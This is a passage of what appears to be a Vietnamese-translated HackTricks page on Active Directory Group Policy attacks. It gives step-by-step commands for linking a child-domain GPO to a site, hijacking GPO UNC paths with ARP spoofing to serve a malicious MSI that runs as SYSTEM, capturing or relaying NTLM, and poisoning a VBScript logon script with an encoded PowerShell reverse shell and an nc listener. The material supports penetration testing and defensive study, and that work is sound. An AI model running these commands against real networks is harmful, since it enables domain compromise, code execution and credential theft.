Xác định site của DC mục tiêu bằng `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Chuẩn bị một GPO miền con với hành động **phía máy tính** , chẳng hạn như Tác vụ tức thời được mô tả [ở trên](#abuse-gpo---new-gpoimmediatetask). GroupPolicyBackdoor có thể chèn một tác vụ kèm bộ lọc tên máy tính, giới hạn những máy chủ nào trong site chạy tác vụ đó.<sup>[[20]](#references)[[22]](#references)</sup> Xác nhận máy tính mục tiêu có quyền **Đọc** và **Áp dụng Chính sách Nhóm** trên GPO miền con, đồng thời có thể truy cập GPC/GPT qua LDAP và SMB.<sup>[[20]](#references)[[24]](#references)</sup>

Từ một shell đang chạy với quyền SYSTEM **trên DC miền con**, chỉ định chính DC đó cho `New-GPLink` bằng tham số `-Server`. Nếu không có giá trị ghi đè này, cmdlet có thể liên hệ với một DC khác, nơi SID SYSTEM cục bộ của DC miền con không có quyền ghi vào site. Chỉ định `-Domain` để cmdlet phân giải GPO trong miền con.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Chờ sao chép phân vùng Configuration và làm mới chính sách, sau đó xác minh **chính sách kết quả trên DC mục tiêu**, chứ không chỉ kiểm tra giá trị `gPLink`. Đường tấn công thất bại nếu mục tiêu không thể truy cập GPO của miền con hoặc bị lọc. Để biết bối cảnh về ranh giới tin cậy, xem [leo thang đặc quyền trong rừng miền](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + chiếm quyền đường dẫn UNC (giả mạo ARP)

Quyền `WriteGPLink` trên OU/miền cho phép bạn sửa thuộc tính `gPLink` của vùng chứa mục tiêu và **buộc một GPO hiện có được áp dụng** mà không cần chỉnh sửa chính GPO đó. Điều này trở nên đáng chú ý khi GPO được liên kết đã tham chiếu nội dung từ xa qua **đường dẫn UNC** (`\\HOST\share\...`), vì người dùng đã xác thực có thể đọc **SYSVOL** và tìm kiếm ngoại tuyến các chính sách có thể tái sử dụng.<sup>[[11]](#references)</sup>

Quy trình tổng quan:

1. Dùng BloodHound để xác định một principal có quyền `WriteGPLink` trên một OU và liệt kê các máy tính/người dùng bên trong OU đó.
2. Sao chép `SYSVOL` ở chế độ chỉ đọc và phân tích các GPO để tìm **Cài đặt phần mềm**, **ánh xạ ổ đĩa** (`Drives.xml`) và **tập lệnh đăng nhập/khởi động** tham chiếu đến đường dẫn UNC.
3. Ưu tiên các chính sách trỏ đến **tên máy chủ trực tiếp** (ví dụ `\\DC02\share\pkg.msi`) thay vì đường dẫn DFS/không gian tên miền, vì đường dẫn dựa trên tên máy chủ dễ chuyển hướng hơn bằng giả mạo L2.
4. Thêm GUID của GPO đã chọn vào `gPLink` của OU mục tiêu để máy nạn nhân xử lý chính sách hiện có đó.
5. Trong cùng miền quảng bá, giả mạo ARP máy chủ UNC và liên kết IP của nó cục bộ (`ip addr add <target_ip>/32 dev <iface>`) để lưu lượng SMB của máy nạn nhân đến được máy chủ của bạn.
6. Cung cấp đường dẫn/tên tệp mong đợi từ máy chủ SMB của kẻ tấn công (ví dụ `smbserver.py`) và chờ quá trình xử lý chính sách thông thường.

Ví dụ về thu thập `SYSVOL` và đối chiếu GPO:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Liên kết GPO hiện có với OU mục tiêu:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Chiếm quyền UNC trong Cài đặt phần mềm -> SYSTEM

Nếu GPO được liên kết triển khai MSI từ đường dẫn UNC, máy khách sẽ tải MSI trong quá trình **khởi động máy tính** và cài đặt bằng quyền **`NT AUTHORITY\SYSTEM`**. Bằng cách giả mạo máy chủ được tham chiếu và cung cấp MSI độc hại ở **cùng chia sẻ/đường dẫn/tên**, bạn có thể biến `WriteGPLink` thành khả năng thực thi mã với quyền SYSTEM **mà không sửa đổi SYSVOL**.

Các ràng buộc quan trọng:

- **Thời điểm rất quan trọng**: liên kết mới được nhận diện khi làm mới chính sách (thường khoảng 90 phút), nhưng **Cài đặt phần mềm** thường được kích hoạt khi **khởi động lại**.
- Windows Installer thường theo dõi việc triển khai bằng **`ProductCode`** của gói. Nếu sản phẩm đã được cài đặt, quá trình triển khai có thể bị bỏ qua.
- Để tránh trình cài đặt từ chối, hãy vá MSI giả mạo để **`ProductCode`** và **`PackageCode`** của nó khớp với gói hợp lệ mà GPO mong đợi.
- Các tệp quảng bá `.aas` cũ có thể vẫn còn trong `SYSVOL`, vì vậy hãy xác minh rằng việc triển khai vẫn có vẻ đang hoạt động trước khi dựa vào nó.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Chiếm quyền UNC ánh xạ ổ đĩa -> thu thập NTLM / chuyển tiếp WebDAV

Ánh xạ ổ đĩa GPP trong `Drives.xml` khiến người dùng xác thực với đường dẫn UNC đã cấu hình khi đăng nhập hoặc kết nối lại. Nếu giả mạo máy chủ được tham chiếu, bạn có thể thu thập **NetNTLMv2**. Nếu cố ý làm cho SMB thất bại, Windows có thể thử lại qua **WebDAV**, gửi **NTLM qua HTTP**, linh hoạt hơn nhiều khi chuyển tiếp đến **LDAP(S)**, **AD CS** hoặc **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Chiếm quyền UNC của tập lệnh đăng nhập/khởi động

Mẫu tương tự áp dụng cho các tập lệnh lưu trữ trên UNC được phát hiện trong `SYSVOL`:

- **Tập lệnh đăng nhập** thường chạy trong ngữ cảnh của **người dùng** .
- **Tập lệnh khởi động** thường chạy trong ngữ cảnh của **máy tính / SYSTEM** .

Nếu đường dẫn tập lệnh trỏ đến tên máy chủ có thể giả mạo, hãy chuyển hướng máy chủ UNC và cung cấp nội dung tập lệnh thay thế từ vị trí dự kiến.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Đầu độc tập lệnh đăng nhập SYSVOL/NETLOGON

Các đường dẫn có quyền ghi bên dưới `\\<dc>\SYSVOL\<domain>\scripts\` hoặc `\\<dc>\NETLOGON\` cho phép sửa đổi tập lệnh đăng nhập được thực thi khi người dùng đăng nhập thông qua GPO. Điều này cho phép thực thi mã trong ngữ cảnh bảo mật của người dùng đang đăng nhập.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Tìm tập lệnh đăng nhập
- Kiểm tra thuộc tính người dùng để tìm tập lệnh đăng nhập đã cấu hình:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Quét các phần chia sẻ trong miền để tìm lối tắt hoặc tham chiếu đến tập lệnh:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Phân tích cú pháp các tệp `.lnk` để xác định đích trỏ vào SYSVOL/NETLOGON (mẹo hữu ích cho DFIR và cho kẻ tấn công không có quyền truy cập GPO trực tiếp):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound hiển thị thuộc tính tập lệnh đăng nhập `scriptPath` của đối tượng người dùng nếu có. Các tập lệnh đăng nhập được cấu hình bằng GPO là một tham chiếu chính sách riêng, vì vậy hãy kiểm tra cả GPO áp dụng.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Xác minh quyền ghi (đừng tin danh sách phần chia sẻ)
Công cụ tự động có thể hiển thị SYSVOL/NETLOGON ở chế độ chỉ đọc ngay cả khi tập lệnh cụ thể có ACL NTFS khác. Trước tiên, hãy kiểm tra chỉ đọc tệp đó và thư mục cha; các mục ACE Allow khớp vẫn là ứng viên, vì quyền truy cập SMB và NTFS thực tế, ACE Deny cũng như mã thông báo hiện tại đều có ảnh hưởng:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Mọi thử nghiệm ghi được ủy quyền cần nhắm đúng mục tiêu và có thể hoàn tác, đồng thời phải sao lưu rồi khôi phục tập lệnh gốc. Đừng ghi đè tập lệnh đăng nhập đang hoạt động chỉ để thử quyền truy cập; thao tác ghi thành công có thể chạy vào lần đăng nhập tiếp theo của người dùng.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Đầu độc tập lệnh đăng nhập VBScript để thực thi mã từ xa
Nối thêm lệnh khởi chạy reverse shell PowerShell (tạo từ revshells.com) và giữ nguyên logic ban đầu để tránh làm hỏng chức năng nghiệp vụ:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Mở trình lắng nghe trên máy chủ của bạn và chờ lần đăng nhập tương tác tiếp theo:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Mã chạy dưới mã thông báo của người dùng đang đăng nhập (không phải SYSTEM). Phạm vi là liên kết GPO (OU, site, miền) áp dụng tập lệnh đó.
- Sau khi sử dụng, hãy dọn dẹp bằng cách khôi phục nội dung/dấu thời gian ban đầu.


## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Lạm dụng ACL/ACE của Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Tài khoản đặc quyền và đặc quyền mã thông báo](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – Bản cập nhật đường tấn công ACL](https://wald0.com/?p=112)
- [4] [Liệt kê ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Nâng cao đặc quyền bằng ACL trong Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Quét các đặc quyền và tài khoản đặc quyền trong Active Directory](https://adsecurity.org/?p=3658)
- [7] [Bộ khởi tạo ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – Thao tác thuộc tính/UAC của AD từ Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (tư cách thành viên nhóm)](https://www.samba.org/)
- [10] [HTB Puppy: Lạm dụng ACL AD, bẻ khóa Argon2 của KeePassXC và giải mã DPAPI để chiếm quyền quản trị DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - Quanh quẩn với ARP rồi tìm ra: Chiếm quyền các đường dẫn UNC của GPO để thực thi mã và chuyển tiếp NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: khai thác GPO của Active Directory thông qua chuyển tiếp NTLM và nhiều hơn nữa](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU có gì vui? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: khai thác các vectơ tấn công ACL của Đơn vị Tổ chức ẩn trong Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Mô phỏng các dịch vụ Active Directory hợp pháp trên mạng: trường hợp khai thác GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — Di chuyển giữa các OU và lạm dụng ACL kế thừa](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [Bộ lọc SID có phải là ranh giới bảo mật giữa các miền không? (Phần 4) - Tấn công GPO trên site](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Site vô hình: Liệt kê và tấn công các site Active Directory](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [Cửa hậu Group Policy](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Phạm vi Group Policy trong Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
